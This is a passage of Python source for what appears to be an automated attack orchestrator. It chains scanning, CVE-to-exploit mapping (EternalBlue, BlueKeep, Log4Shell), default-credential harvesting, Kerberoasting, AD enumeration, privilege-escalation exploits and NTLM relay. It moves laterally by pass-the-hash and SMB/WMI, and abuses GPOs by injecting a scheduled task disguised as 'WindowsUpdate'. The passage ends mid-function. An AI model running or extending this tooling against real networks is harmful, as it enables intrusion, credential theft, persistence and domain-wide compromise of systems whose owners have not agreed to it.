
            # Extract OS info - os_fingerprint has 'os' and 'confidence' keys
            os_fp = host_data.get('os_fingerprint', {})
            os_name = os_fp.get('os', os_fp.get('name', 'Unknown'))

            profile = HostProfile(
                ip=ip,
                hostname=host_data.get('target', host_data.get('hostname', ip)),
                os_fingerprint=os_name,
                services=host_data.get('services', []),
            )

            with self._lock:
                self.state.hosts[ip] = profile
                # Add to attack graph
                self.attack_graph.add_host(profile)
                self.track_connection(ip)

            self._emit('on_host_discovered', profile)

        # === Enhanced Service Detection with AdvancedRecon ===
        if self.advanced_recon:
            for ip, profile in self.state.hosts.items():
                try:
                    # Use AdvancedRecon for better banner grabbing and version detection
                    enhanced_services = self.advanced_recon.scan_common_ports(ip)
                    for svc in enhanced_services:
                        # Find matching service in profile and enhance it
                        for existing_svc in profile.services:
                            if not isinstance(existing_svc, dict):
                                continue
                            if existing_svc.get('port') == getattr(svc, 'port', 0):
                                # Enhance with better version info
                                if hasattr(svc, 'version') and svc.version:
                                    existing_svc['version'] = svc.version
                                if hasattr(svc, 'banner') and svc.banner:
                                    existing_svc['banner'] = svc.banner
                                if hasattr(svc, 'weaknesses') and svc.weaknesses:
                                    existing_svc['weaknesses'] = svc.weaknesses
                                # Convert CVE strings to dicts for GUI compatibility
                                if hasattr(svc, 'cves') and svc.cves:
                                    cve_dicts = []
                                    for cve_id in svc.cves:
                                        if isinstance(cve_id, str):
                                            cve_dicts.append({
                                                'cve_id': cve_id,
                                                'id': cve_id,
                                                'severity': 'UNKNOWN',
                                                'cvss': 0.0,
                                                'service': existing_svc.get('service', ''),
                                            })
                                        elif isinstance(cve_id, dict):
                                            cve_dicts.append(cve_id)
                                    existing_svc['cves'] = cve_dicts
                                break
                except Exception:
                    pass  # Continue even if advanced recon fails

        self.state.progress = 35
        self._emit('on_phase_complete', {'phase': 'scanning', 'host_count': len(hosts)})

    def _phase_web_security(self, target: str):
        """Phase 3: Web Security Analysis (SSL, Headers, CORS, WAF, Rate Limits)"""
        self.state.phase = "web_security"
        self.state.progress = 40

        web_results = {
            'ssl': [],
            'headers': [],
            'cors': [],
            'waf': [],
            'rate_limits': [],
        }

        # Get all HTTP/HTTPS hosts
        web_hosts = []
        for ip, profile in self.state.hosts.items():
            for svc in profile.services:
                if not isinstance(svc, dict):
                    continue
                if svc.get('service') in ['http', 'https'] or svc.get('port') in [80, 443, 8080, 8443]:
                    scheme = 'https' if svc.get('port') in [443, 8443] or svc.get('service') == 'https' else 'http'
                    web_hosts.append(f"{scheme}://{ip}:{svc.get('port', 80)}")

        # Also add original target if it looks like a domain
        if not target.replace('.', '').replace('-', '').replace('/', '').isdigit():
            if not target.startswith('http'):
                web_hosts.append(f'https://{target}')
            else:
                web_hosts.append(target)

        for url in web_hosts[:10]:  # Limit to avoid overwhelming
            # SSL Analysis - check both modules dict and direct attribute
            ssl_module = self.modules.get('ssl_analyzer') or self.ssl_analyzer
            if ssl_module:
                try:
                    if hasattr(ssl_module, 'analyze'):
                        result = ssl_module.analyze(url)
                    elif hasattr(ssl_module, 'scan'):
                        result = ssl_module.scan(url)
                    else:
                        result = None
                    if result:
                        if hasattr(result, '__dataclass_fields__'):
                            result = asdict(result)
                        web_results['ssl'].append({'url': url, 'result': result})
                except Exception:
                    pass

            # Security Headers
            header_module = self.modules.get('header_auditor') or self.header_auditor
            if header_module:
                try:
                    if hasattr(header_module, 'audit'):
                        result = header_module.audit(url)
                    elif hasattr(header_module, 'scan'):
                        result = header_module.scan(url)
                    else:
                        result = None
                    if result:
                        if hasattr(result, '__dataclass_fields__'):
                            result = asdict(result)
                        web_results['headers'].append({'url': url, 'result': result})
                except Exception:
                    pass

            # CORS Analysis
            cors_module = self.modules.get('cors_scanner') or self.cors_scanner
            if cors_module:
                try:
                    if hasattr(cors_module, 'scan'):
                        result = cors_module.scan(url)
                    elif hasattr(cors_module, 'check'):
                        result = cors_module.check(url)
                    else:
                        result = None
                    if result:
                        if hasattr(result, '__dataclass_fields__'):
                            result = asdict(result)
                        if isinstance(result, dict) and result.get('vulnerabilities'):
                            web_results['cors'].append({'url': url, 'result': result})
                        elif result:
                            web_results['cors'].append({'url': url, 'result': result})
                except Exception:
                    pass

            # WAF Detection
            waf_module = self.modules.get('waf_detector') or self.waf_detector
            if waf_module:
                try:
                    if hasattr(waf_module, 'detect'):
                        result = waf_module.detect(url)
                    elif hasattr(waf_module, 'scan'):
                        result = waf_module.scan(url)
                    else:
                        result = None
                    if result:
                        if hasattr(result, '__dataclass_fields__'):
                            result = asdict(result)
                        web_results['waf'].append({'url': url, 'result': result})
                except Exception:
                    pass

            # Rate Limit Testing
            rate_module = self.modules.get('rate_limiter') or self.rate_scanner
            if rate_module:
                try:
                    if hasattr(rate_module, 'test'):
                        result = rate_module.test(url)
                    elif hasattr(rate_module, 'scan'):
                        result = rate_module.scan(url)
                    else:
                        result = None
                    if result:
                        if hasattr(result, '__dataclass_fields__'):
                            result = asdict(result)
                        web_results['rate_limits'].append({'url': url, 'result': result})
                except Exception:
                    pass

        # Feed web vulns into host profiles
        for ip, profile in self.state.hosts.items():
            for category, results in web_results.items():
                for entry in results:
                    if ip in entry.get('url', ''):
                        profile.web_vulns.append({
                            'type': category,
                            'details': entry.get('result', {})
                        })

        self.state.unified_risk_report['web_security'] = web_results
        self.state.progress = 50
        self._emit('on_phase_complete', {'phase': 'web_security', 'results': web_results})

    def _phase_intelligence(self):
        """Phase 4: CVE Intelligence & Exploit Mapping"""
        self.state.phase = "intelligence"
        self.state.progress = 55

        # CVE Matching
        if 'cve_intel' in self.modules:
            cve_intel = self.modules['cve_intel']

            for ip, profile in self.state.hosts.items():
                for service in profile.services:
                    svc_name = service.get('service', '')
                    version = service.get('version', '')
                    banner = service.get('banner', '')

                    # Search for CVEs - use match_service with banner for better matching
                    try:
                        if hasattr(cve_intel, 'match_service'):
                            cves = cve_intel.match_service(svc_name, version, banner)
                        elif hasattr(cve_intel, 'search_cves'):
                            cves = cve_intel.search_cves(f"{svc_name} {version} {banner}")
                        elif hasattr(cve_intel, 'search'):
                            cves = cve_intel.search(f"{svc_name} {version} {banner}")
                        else:
                            cves = []

                        if hasattr(cves, '__dataclass_fields__'):
                            cves = asdict(cves)
                        if isinstance(cves, dict):
                            cves = cves.get('cves', cves.get('matches', []))

                        # Track existing CVE IDs to avoid duplicates
                        existing_cve_ids = {c.get('id', c.get('cve_id', '')) for c in profile.cves}

                        for cve in cves:
                            if isinstance(cve, str):
                                cve = {'id': cve}
                            cve_id = cve.get('id', cve.get('cve_id', ''))

                            # Skip if CVE already added for this host
                            if cve_id in existing_cve_ids:
                                continue
                            existing_cve_ids.add(cve_id)

                            cve['service'] = svc_name
                            cve['port'] = service.get('port')
                            profile.cves.append(cve)
                            self._emit('on_cve_found', {'host': ip, 'cve': cve})

                            # Map CVE to exploits
                            if cve_id in self.cve_exploit_map:
                                existing_exploit_ids = {e.get('id', '') for e in profile.exploits}
                                for exploit_id in self.cve_exploit_map[cve_id]:
                                    if exploit_id not in existing_exploit_ids:
                                        profile.exploits.append({
                                            'id': exploit_id,
                                            'cve': cve_id,
                                            'service': svc_name,
                                            'port': service.get('port'),
                                            'auto_matched': True,
                                        })
                                        self._emit('on_exploit_matched', {'host': ip, 'exploit': exploit_id, 'cve': cve_id})
                    except Exception:
                        pass

        # Always match exploits by service type (don't require exploit_framework module)
        for ip, profile in self.state.hosts.items():
            for service in profile.services:
                svc_name = service.get('service', '').lower()
                # Match exploits by service type
                self._match_exploits_for_service(profile, service)

        self.state.progress = 62

        # Credential scanning - check for default creds and anonymous access
        self._phase_credential_scan()

        # === LDAP BloodHound AD Enumeration ===
        if LDAP_BLOODHOUND_AVAILABLE and LDAPBloodHound:
            try:
                # Detect domain from discovered services
                domain = None
                for ip, profile in self.state.hosts.items():
                    for svc in profile.services:
                        if svc.get('service', '').lower() in ['ldap', 'ldaps', 'kerberos']:
                            # Extract domain from banner or hostname
                            banner = svc.get('banner', '')
                            if 'DC=' in banner:
                                import re
                                match = re.search(r'DC=([^,]+)', banner)
                                if match:
                                    domain = match.group(1)
                                    break
                    if domain:
                        break

                if domain:
                    bloodhound = LDAPBloodHound()
                    ad_results = bloodhound.enumerate_ad(domain, collect_sessions=True)

                    if ad_results.get('status') == 'successful':
                        self._emit('on_bloodhound_complete', {
                            'domain': domain,
                            'users': ad_results['details'].get('users', 0),
                            'computers': ad_results['details'].get('computers', 0),
                            'groups': ad_results['details'].get('groups', 0)
                        })

                        # Store AD data for attack path analysis
                        self.state.ad_enumeration = bloodhound.ad_data

                        # Identify attack paths
                        attack_paths = bloodhound.identify_attack_paths()
                        if attack_paths.get('admin_users'):
                            self._emit('on_attack_path_found', {
                                'type': 'admin_users',
                                'targets': attack_paths['admin_users']
                            })
            except Exception:
                pass

        # === Kerberoasting for Service Account Credentials ===
        if KERBEROASTING_AVAILABLE and Kerberoasting:
            try:
                for ip, profile in self.state.hosts.items():
                    for svc in profile.services:
                        if svc.get('port') == 88 or svc.get('service', '').lower() == 'kerberos':
                            kerberoast = Kerberoasting()

                            # Extract domain from host
                            domain = getattr(self.state, 'ad_enumeration', {}).get('domain', None)
                            if not domain:
                                continue

                            tgs_results = kerberoast.extract_tgs_tickets(domain)

                            if tgs_results.get('status') == 'successful':
                                self._emit('on_kerberoast_complete', {
                                    'tickets': tgs_results['details'].get('tgs_tickets_extracted', 0),
                                    'domain': domain
                                })

                                # Store TGS tickets for offline cracking
                                profile.kerberos_tickets = kerberoast.tgs_tickets
                            break
            except Exception:
                pass

        self.state.progress = 65
        self._emit('on_phase_complete', {'phase': 'intelligence'})

    def _match_exploits_for_service(self, profile: HostProfile, service: Dict):
        """Match exploits for a specific service"""
        svc_name = service.get('service', '').lower()
        port = service.get('port', 0)

        # Service-based exploit matching
        service_exploits = {
            'smb': ['exploit/windows/smb/ms17_010_eternalblue', 'exploit/windows/smb/psexec'],
            'rdp': ['exploit/windows/rdp/cve_2019_0708_bluekeep'],
            'ssh': ['exploit/linux/ssh/ssh_auth_bypass', 'auxiliary/scanner/ssh/ssh_login'],
            'mysql': ['exploit/mysql/mysql_auth_bypass', 'auxiliary/scanner/mysql/mysql_login'],
            'mssql': ['exploit/windows/mssql/mssql_payload', 'auxiliary/scanner/mssql/mssql_login'],
            'http': ['exploit/multi/http/log4shell', 'exploit/multi/http/struts2_rce', 'exploit/multi/http/apache_path_traversal'],
            'https': ['exploit/multi/http/log4shell', 'exploit/multi/http/struts2_rce', 'exploit/multi/http/apache_path_traversal'],
            'ftp': ['exploit/unix/ftp/vsftpd_234_backdoor', 'auxiliary/scanner/ftp/anonymous'],
            'telnet': ['auxiliary/scanner/telnet/telnet_login'],
            'redis': ['exploit/linux/redis/redis_unauth_exec'],
            'mongodb': ['exploit/linux/misc/mongodb_unauth_exec'],
            'vnc': ['auxiliary/scanner/vnc/vnc_login', 'exploit/multi/vnc/vnc_keyboard_exec'],
            'smtp': ['auxiliary/scanner/smtp/smtp_relay', 'auxiliary/scanner/smtp/smtp_enum'],
            'ldap': ['exploit/windows/ldap/cve_2021_42278_nopac'],
            'pop3': ['auxiliary/scanner/pop3/pop3_login'],
            'imap': ['auxiliary/scanner/imap/imap_login'],
        }

        if svc_name in service_exploits:
            for exploit_id in service_exploits[svc_name]:
                # Check if already added
                existing = [e.get('id', '') for e in profile.exploits if isinstance(e, dict)]
                if exploit_id not in existing:
                    exploit_info = {
                        'id': exploit_id,
                        'service': svc_name,
                        'port': port,
                        'auto_matched': True,
                        'reliability': 'good',
                    }
                    profile.exploits.append(exploit_info)
                    # Emit event for GUI updates
                    self._emit('on_exploit_matched', {
                        'host': profile.ip if hasattr(profile, 'ip') else 'unknown',
                        'exploit': exploit_id,
                        'service': svc_name,
                        'port': port
                    })

    def _phase_credential_scan(self):
        """
        Credential Discovery Phase - Test for default/weak credentials.

        Checks:
        - Anonymous access (FTP, Redis, MongoDB, VNC)
        - Default credentials (SSH, FTP, Telnet, HTTP Basic)
        - Credential files on web servers
        - SNMP community strings
        - Null SMB sessions
        """
        try:
            from modules.auxiliary.credential_scanner import CredentialScanner
        except ImportError:
            self._emit('on_phase_complete', {'phase': 'credential_scan', 'error': 'Scanner not available'})
            return

        scanner = CredentialScanner(timeout=self.stealth_config.get('timeout', 5), verbose=True)

        for ip, profile in self.state.hosts.items():
            if not profile.services:
                continue

            self._emit('on_phase_complete', {'phase': 'credential_scan_start', 'host': ip})

            try:
                # Run credential scanner against host
                discovered = scanner.scan_host(ip, profile.services)

                for cred in discovered:
                    # Store credential in profile
                    cred_dict = cred.to_dict() if hasattr(cred, 'to_dict') else dict(cred)
                    profile.credentials.append(cred_dict)

                    # Emit credential found event
                    self._emit('on_credential_captured', {
                        'host': ip,
                        'username': cred_dict.get('username', ''),
                        'service': cred_dict.get('service', ''),
                        'port': cred_dict.get('port', 0),
                        'access_level': cred_dict.get('access_level', 'unknown'),
                        'credential_type': cred_dict.get('credential_type', 'password'),
                        'verified': cred_dict.get('verified', False),
                    })

                    # Log discovery
                    access = cred_dict.get('access_level', 'unknown')
                    svc = cred_dict.get('service', 'unknown')
                    user = cred_dict.get('username', 'unknown')

                    if cred_dict.get('verified'):
                        self._emit('on_phase_complete', {
                            'phase': 'credential_found',
                            'message': f"[CRED] {ip}:{svc} - {user} ({access} access) VERIFIED"
                        })

            except Exception as e:
                self._emit('on_phase_complete', {'phase': 'credential_scan_error', 'host': ip, 'error': str(e)})

        # Store scanner stats
        self.state.unified_risk_report['credential_scan'] = scanner.scan_stats

    def _phase_attack_surface(self):
        """Phase 5: Attack Surface Analysis & Risk Scoring"""
        self.state.phase = "attack_surface"
        self.state.progress = 70

        for ip, profile in self.state.hosts.items():
            # Calculate risk score (0-10)
            risk = 0.0

            # CVE-based risk
            critical_cves = len([c for c in profile.cves if isinstance(c, dict) and (c.get('severity') == 'CRITICAL' or c.get('cvss', 0) >= 9.0)])
            high_cves = len([c for c in profile.cves if isinstance(c, dict) and (c.get('severity') == 'HIGH' or 7.0 <= c.get('cvss', 0) < 9.0)])
            risk += min(critical_cves * 2.0, 4.0)  # Max 4 from critical CVEs
            risk += min(high_cves * 0.5, 2.0)  # Max 2 from high CVEs

            # Exploit availability
            verified_exploits = len([e for e in profile.exploits if isinstance(e, dict) and e.get('reliability') in ['excellent', 'good']])
            risk += min(verified_exploits * 0.5, 2.0)  # Max 2 from exploits

            # Dangerous services
            dangerous_services = {'smb', 'rdp', 'telnet', 'vnc', 'redis', 'mongodb', 'mssql'}
            for svc in profile.services:
                if not isinstance(svc, dict):
                    continue
                if svc.get('service', '').lower() in dangerous_services:
                    risk += 0.5

            # Web vulnerabilities
            risk += min(len(profile.web_vulns) * 0.3, 1.0)

            profile.risk_score = min(risk, 10.0)

            # Calculate pivot score (how useful for lateral movement)
            pivot = 0.0
            pivot_services = {'smb', 'ssh', 'rdp', 'winrm', 'psexec'}
            for svc in profile.services:
                if not isinstance(svc, dict):
                    continue
                if svc.get('service', '').lower() in pivot_services:
                    pivot += 2.0

            # Credentials increase pivot potential
            pivot += len(profile.credentials) * 1.0

            profile.pivot_score = min(pivot, 10.0)

            # Identify lateral movement paths
            profile.lateral_paths = self._identify_lateral_paths(profile)

            # Identify persistence methods
            profile.persistence_methods = self._identify_persistence_methods(profile)

        # Run attack surface analyzer if available
        if 'attack_surface' in self.modules:
            try:
                analyzer = self.modules['attack_surface']
                for ip, profile in self.state.hosts.items():
                    result = analyzer.analyze({'ip': ip, 'services': profile.services})
                    if hasattr(result, '__dataclass_fields__'):
                        result = asdict(result)
                    profile.attack_surface = result
            except Exception:
                pass

        self.state.progress = 75
        self._emit('on_phase_complete', {'phase': 'attack_surface'})

    def _identify_lateral_paths(self, profile: HostProfile) -> List[str]:
        """Identify lateral movement opportunities"""
        paths = []

        for svc in profile.services:
            svc_name = svc.get('service', '').lower()
            port = svc.get('port', 0)

            if svc_name == 'smb' or port == 445:
                paths.extend(['Pass-the-Hash (PtH)', 'PsExec', 'SMB Relay', 'Admin$ Share'])
            elif svc_name == 'rdp' or port == 3389:
                paths.extend(['RDP Session Hijacking', 'RDP Tunneling', 'Restricted Admin Mode'])
            elif svc_name == 'ssh' or port == 22:
                paths.extend(['SSH Key Reuse', 'SSH Agent Forwarding', 'SSH Tunneling'])
            elif svc_name == 'winrm' or port in [5985, 5986]:
                paths.extend(['PowerShell Remoting', 'Evil-WinRM', 'WMI Exec'])
            elif svc_name == 'mssql' or port == 1433:
                paths.extend(['xp_cmdshell', 'Linked Server Pivot', 'SQL Agent Jobs'])
            elif svc_name == 'ldap' or port in [389, 636]:
                paths.extend(['LDAP Relay', 'DCSync', 'BloodHound Path'])

        return list(set(paths))

    def _identify_persistence_methods(self, profile: HostProfile) -> List[str]:
        """Identify persistence options"""
        methods = []
        os_type = profile.os_fingerprint.lower()

        for svc in profile.services:
            svc_name = svc.get('service', '').lower()

            if svc_name in ['smb', 'rdp', 'winrm']:
                methods.extend(['Registry Run Keys', 'Scheduled Tasks', 'WMI Subscriptions', 'Service Installation'])
            elif svc_name == 'ssh':
                methods.extend(['Authorized Keys', 'SSH Backdoor', 'Cron Jobs', 'Systemd Service'])
            elif svc_name in ['http', 'https']:
                methods.extend(['Web Shell', '.htaccess Backdoor', 'Plugin Backdoor'])

        if 'windows' in os_type:
            methods.extend(['DLL Hijacking', 'COM Hijacking', 'AppInit_DLLs'])
        elif 'linux' in os_type:
            methods.extend(['LD_PRELOAD', 'PAM Backdoor', 'Bashrc Implant'])

        return list(set(methods))

    def _phase_attack_paths(self):
        """Phase 6: Discover and prioritize attack paths"""
        self.state.phase = "attack_paths"
        self.state.progress = 80

        attack_paths = []

        # Sort hosts by risk score
        sorted_hosts = sorted(self.state.hosts.items(), key=lambda x: x[1].risk_score, reverse=True)

        for ip, profile in sorted_hosts:
            if not profile.exploits:
                continue

            # Create attack path for each exploitable host
            for exploit in profile.exploits:
                path = AttackPath(
                    path_id=f"path_{ip}_{exploit['id'].split('/')[-1]}",
                    source_host="attacker",
                    target_host=ip,
                    steps=[
                        {'phase': 'initial_access', 'exploit': exploit['id'], 'target': ip},
                    ],
                    exploits_required=[exploit['id']],
                    success_probability=0.8 if exploit.get('reliability') in ['excellent', 'good'] else 0.5,
                    stealth_rating=0.3 if 'smb' in exploit['id'].lower() else 0.7,
                )

                # Add post-exploitation steps
                svc = exploit.get('service', '')
                if svc in self.service_post_ex_map:
                    for post_ex in self.service_post_ex_map[svc][:2]:
                        path.steps.append({
                            'phase': 'post_exploitation',
                            'module': post_ex,
                            'target': ip,
                        })

                # Add lateral movement if host has pivot potential
                if profile.pivot_score > 3 and profile.lateral_paths:
                    path.steps.append({
                        'phase': 'lateral_movement',
                        'technique': profile.lateral_paths[0],
                        'from': ip,
                    })

                # Add persistence
                if profile.persistence_methods:
                    path.steps.append({
                        'phase': 'persistence',
                        'method': profile.persistence_methods[0],
                        'target': ip,
                    })

                attack_paths.append(path)
                self._emit('on_attack_path_found', path)

        self.state.attack_paths = attack_paths
        self.state.progress = 85
        self._emit('on_phase_complete', {'phase': 'attack_paths', 'count': len(attack_paths)})

    def _phase_exploitation(self):
        """Phase 7: Execute exploitation (requires explicit enable)

        Enhanced with:
        - SmartOrchestrator for intelligent exploit prioritization (CVSS/EPSS/success rate)
        - ExploitExecutor for automatic retry with exponential backoff
        - Circuit breaker to prevent cascading failures
        """
        self.state.phase = "exploitation"
        self.state.progress = 88

        # === Use SmartOrchestrator for intelligent exploit ranking ===
        if self.smart_orchestrator:
            try:
                # Build exploit candidates with scoring
                for ip, profile in self.state.hosts.items():
                    if profile.compromised:
                        continue

                    # Get services for this host
                    discovered_services = [
                        {'name': svc.get('service', ''), 'version': svc.get('version', ''), 'port': svc.get('port', 0)}
                        for svc in profile.services
                    ]

                    # Plan attack chain with SmartOrchestrator
                    chain = self.smart_orchestrator.plan_attack_chain(
                        target=ip,
                        discovered_services=discovered_services,
                        available_exploits=profile.exploits
                    )

                    if chain and hasattr(chain, 'exploits'):
                        # Store prioritized exploit order
                        profile.exploits = sorted(
                            profile.exploits,
                            key=lambda e: chain.get_exploit_priority(e.get('id', '')) if hasattr(chain, 'get_exploit_priority') else 0,
                            reverse=True
                        )
            except Exception:
                pass  # Fall back to default sorting

        # Sort attack paths by success probability
        sorted_paths = sorted(self.state.attack_paths,
                             key=lambda x: x.success_probability, reverse=True)

        for path in sorted_paths[:5]:  # Limit to top 5 paths
            target_ip = path.target_host
            profile = self.state.hosts.get(target_ip)
            if not profile:
                continue

            # Execute exploitation with ExploitExecutor (retry logic)
            exploit_id = path.exploits_required[0] if path.exploits_required else None
            if not exploit_id:
                continue

            # === Use ExploitExecutor with retry logic ===
            if self.exploit_executor:
                try:
                    # Check circuit breaker before attempting
                    breaker = self.circuit_breakers.get('exploit')
                    if breaker and not breaker.is_closed():
                        continue  # Skip if circuit is open

                    # Find exploit details
                    exploit_details = next(
                        (e for e in profile.exploits if e.get('id') == exploit_id),
                        {'id': exploit_id}
                    )

                    # Execute with automatic retry
                    result = self.exploit_executor.execute_exploit(
                        exploit=exploit_details,
                        target_host=target_ip,
                        target_port=exploit_details.get('port', 445),
                        options={'RHOSTS': target_ip}
                    )

                    if result and result.success:
                        profile.compromised = True
                        profile.agent_id = result.session_id
                        self._emit('on_host_compromised', {'host': target_ip, 'exploit': exploit_id})

                        # Update SmartOrchestrator with success
                        if self.smart_orchestrator and hasattr(self.smart_orchestrator, 'learn_from_results'):
                            self.smart_orchestrator.learn_from_results(exploit_id, True)
                    else:
                        # Update SmartOrchestrator with failure
                        if self.smart_orchestrator and hasattr(self.smart_orchestrator, 'learn_from_results'):
                            self.smart_orchestrator.learn_from_results(exploit_id, False)

                except Exception as e:
                    # Record failure in circuit breaker
                    if breaker:
                        breaker.record_failure()

            # === Fallback to legacy exploit_framework ===
            elif 'exploit_framework' in self.modules:
                try:
                    ef = self.modules['exploit_framework']
                    if hasattr(ef, 'run_exploit'):
                        result = ef.run_exploit(exploit_id, target_ip)
                        if result and result.get('success'):
                            profile.compromised = True
                            profile.agent_id = result.get('session_id')
                            self._emit('on_host_compromised', {'host': target_ip, 'exploit': exploit_id})
                except Exception:
                    pass

        # === Local Privilege Escalation on Compromised Hosts ===
        for ip, profile in self.state.hosts.items():
            if not profile.compromised:
                continue

            os_fp = profile.os_fingerprint.lower() if profile.os_fingerprint else ''

            # Linux: CVE-2024-3156 Polkit Privilege Escalation
            if POLKIT_EXPLOIT_AVAILABLE and CVE20243156Polkit and 'linux' in os_fp:
                try:
                    polkit = CVE20243156Polkit()
                    result = polkit.exploit(command="id")

                    if result.get('status') == 'successful':
                        profile.privilege_escalated = True
                        profile.access_level = 'root'
                        self._emit('on_privesc_success', {
                            'host': ip,
                            'exploit': 'CVE-2024-3156',
                            'method': result['details'].get('method', 'Polkit D-Bus bypass')
                        })
                except Exception:
                    pass

            # Windows: CVE-2023-21674 ALPC Elevation
            if ALPC_EXPLOIT_AVAILABLE and CVE202321674ALPCElevation and 'windows' in os_fp:
                try:
                    alpc = CVE202321674ALPCElevation()
                    result = alpc.exploit()

                    if result.get('status') == 'successful':
                        profile.privilege_escalated = True
                        profile.access_level = 'SYSTEM'
                        self._emit('on_privesc_success', {
                            'host': ip,
                            'exploit': 'CVE-2023-21674',
                            'method': result['details'].get('method', 'ALPC handle validation bypass')
                        })

                        # Extract Copilot/AI data if available
                        if result['details'].get('copilot_data_extracted'):
                            self._emit('on_data_exfil', {
                                'host': ip,
                                'type': 'copilot_cache',
                                'data': result['details'].get('leaked_info', {})
                            })
                except Exception:
                    pass

        self.state.progress = 90
        self._emit('on_phase_complete', {'phase': 'exploitation'})

    def _phase_lateral_movement(self):
        """Phase 8: Lateral movement from compromised hosts

        Enhanced with:
        - Credential-based lateral movement execution
        - SMB/WMI/SSH/PSExec lateral techniques
        - Automatic target selection based on credentials
        """
        self.state.phase = "lateral_movement"
        self.state.progress = 93

        compromised_hosts = [ip for ip, p in self.state.hosts.items() if p.compromised]
        lateral_successes = []

        for source_ip in compromised_hosts:
            source_profile = self.state.hosts[source_ip]

            # Get credentials from source host
            available_creds = source_profile.credentials

            # Find targets for lateral movement
            for target_ip, target_profile in self.state.hosts.items():
                if target_ip == source_ip or target_profile.compromised:
                    continue

                # Determine best lateral movement technique based on target services
                lateral_technique = None
                for svc in target_profile.services:
                    if not isinstance(svc, dict):
                        continue
                    port = svc.get('port', 0)
                    svc_name = svc.get('service', '').lower()

                    if svc_name == 'smb' or port == 445:
                        lateral_technique = 'smb_pth' if any(c.get('credential_type') == 'hash' for c in available_creds if isinstance(c, dict)) else 'smb_lateral'
                        break
                    elif svc_name == 'ssh' or port == 22:
                        lateral_technique = 'ssh_keyreuse' if any(c.get('credential_type') == 'ssh_key' for c in available_creds if isinstance(c, dict)) else 'ssh_password'
                        break
                    elif svc_name == 'winrm' or port in [5985, 5986]:
                        lateral_technique = 'wmi_lateral'
                        break
                    elif port == 135:  # RPC
                        lateral_technique = 'psexec_pth'
                        break

                if lateral_technique and available_creds:
                    path_found = {
                        'from': source_ip,
                        'to': target_ip,
                        'technique': lateral_technique,
                        'credentials_available': True,
                        'credential_count': len(available_creds),
                    }
                    self._emit('on_lateral_path_found', path_found)

                    # Attempt lateral movement execution
                    if self._execute_lateral_movement(source_ip, target_ip, lateral_technique, available_creds):
                        target_profile.compromised = True
                        target_profile.pivot_source = source_ip
                        lateral_successes.append({
                            'from': source_ip,
                            'to': target_ip,
                            'technique': lateral_technique
                        })
                        self._emit('on_host_compromised', {
                            'host': target_ip,
                            'method': 'lateral_movement',
                            'technique': lateral_technique,
                            'source': source_ip
                        })

                # Check if lateral movement is possible via stored paths
                elif target_profile.lateral_paths:
                    for path in target_profile.lateral_paths:
                        if isinstance(path, dict):
                            technique = path.get('technique', 'unknown')
                        else:
                            technique = str(path)
                        path_found = {
                            'from': source_ip,
                            'to': target_ip,
                            'technique': technique,
                            'credentials_available': len(available_creds) > 0,
                        }
                        self._emit('on_lateral_path_found', path_found)
                        break  # Only emit first path

        # === NTLM Relay Attack ===
        if NTLM_RELAY_AVAILABLE and NTLMRelay and compromised_hosts:
            try:
                ntlm_relay = NTLMRelay()

                # Find potential relay targets (SMB/LDAP services)
                relay_targets = []
                for ip, profile in self.state.hosts.items():
                    if profile.compromised:
                        continue
                    for svc in profile.services:
                        if svc.get('port') in [445, 389, 636]:
                            relay_targets.append((ip, svc.get('port')))

                # Start relay listener on compromised host
                if relay_targets:
                    listen_host = compromised_hosts[0]
                    target_ip, target_port = relay_targets[0]

                    relay_result = ntlm_relay.relay_attack(
                        listen_host=listen_host,
                        listen_port=445,
                        target=target_ip,
                        target_port=target_port
                    )

                    if relay_result.get('status') == 'successful':
                        target_profile = self.state.hosts.get(target_ip)
                        if target_profile:
                            target_profile.compromised = True
                            target_profile.pivot_source = listen_host
                            lateral_successes.append({
                                'from': listen_host,
                                'to': target_ip,
                                'technique': 'ntlm_relay'
                            })
                            self._emit('on_host_compromised', {
                                'host': target_ip,
                                'method': 'ntlm_relay',
                                'technique': 'Drop-the-MIC'
                            })
            except Exception:
                pass

        # === GPO Abuse for Domain-Wide Lateral Movement ===
        if GPO_ABUSE_AVAILABLE and GPOAbuse:
            try:
                # Check if we have AD enumeration data
                ad_data = getattr(self.state, 'ad_enumeration', None)
                if ad_data and ad_data.get('gpos'):
                    gpo_abuse = GPOAbuse()

                    # Find writable GPOs
                    domain = ad_data.get('domain', '')
                    if domain:
                        writable_gpos = gpo_abuse.list_writable_gpos(domain)

                        for gpo in writable_gpos[:2]:  # Limit to 2 GPOs
                            gpo_id = gpo.get('Id', '')
                            gpo_name = gpo.get('DisplayName', '')

                            if gpo_id:
                                # Inject scheduled task into GPO
                                inject_result = gpo_abuse.inject_scheduled_task(
                                    gpo_id=gpo_id,
                                    gpo_name=gpo_name,
                                    domain=domain,
                                    command="cmd.exe /c whoami > C:\\Windows\\Temp\\gpo_test.txt",
                                    task_name="WindowsUpdate"
                                )

                                if inject_result.get('status') == 'successful':
                                    self._emit('on_gpo_abuse', {
                                        'gpo_name': gpo_name,
                                        'technique': 'scheduled_task_injection',
                                        'domain_wide': True
                                    })

                                    # Force GPUpdate
                                    gpo_abuse.force_gpupdate(domain)

                                    # Mark all domain computers as potential targets
                                    for ip, profile in self.state.hosts.items():
                                        if 'windows' in (profile.os_fingerprint or '').lower():
                                            profile.gpo_backdoored = True
                                    break
            except Exception:
                pass

        # Store lateral movement results
        self.state.kill_chain_status['lateral_movement'] = {
            'attempts': len(compromised_hosts),
            'successes': len(lateral_successes),
            'paths': lateral_successes
        }

        self.state.progress = 95
        self._emit('on_phase_complete', {'phase': 'lateral_movement', 'successes': len(lateral_successes)})

    def _execute_lateral_movement(self, source_ip: str, target_ip: str, technique: str, credentials: List[Dict]) -> bool:
        """
        Execute lateral movement using available credentials and technique.
        Returns True if lateral movement was successful.
        """
        if not credentials:
            return False

        # Try each credential
        for cred in credentials:
            if not isinstance(cred, dict):
                continue

            username = cred.get('username', '')
            cred_type = cred.get('credential_type', 'password')

            try:
                # SMB Pass-the-Hash
                if technique == 'smb_pth' and cred_type == 'hash':
                    try:
                        from modules.lateral.psexec_pth import PSExecPTH
                        module = PSExecPTH()
                        result = module.execute(target_ip, username, cred.get('hash', ''))
                        if result and result.get('success'):
                            return True
                    except ImportError:
                        pass

                # SMB Lateral with password
                elif technique == 'smb_lateral' and cred_type == 'password':
                    try:
                        from modules.lateral.smb_lateral import SMBLateral
                        module = SMBLateral()
                        result = module.execute(target_ip, username, cred.get('password', ''))
                        if result and result.get('success'):
                            return True
                    except ImportError:
                        pass

                # WMI Lateral
                elif technique == 'wmi_lateral':
                    try:
                        from modules.lateral.wmi_lateral import WMILateral
                        module = WMILateral()
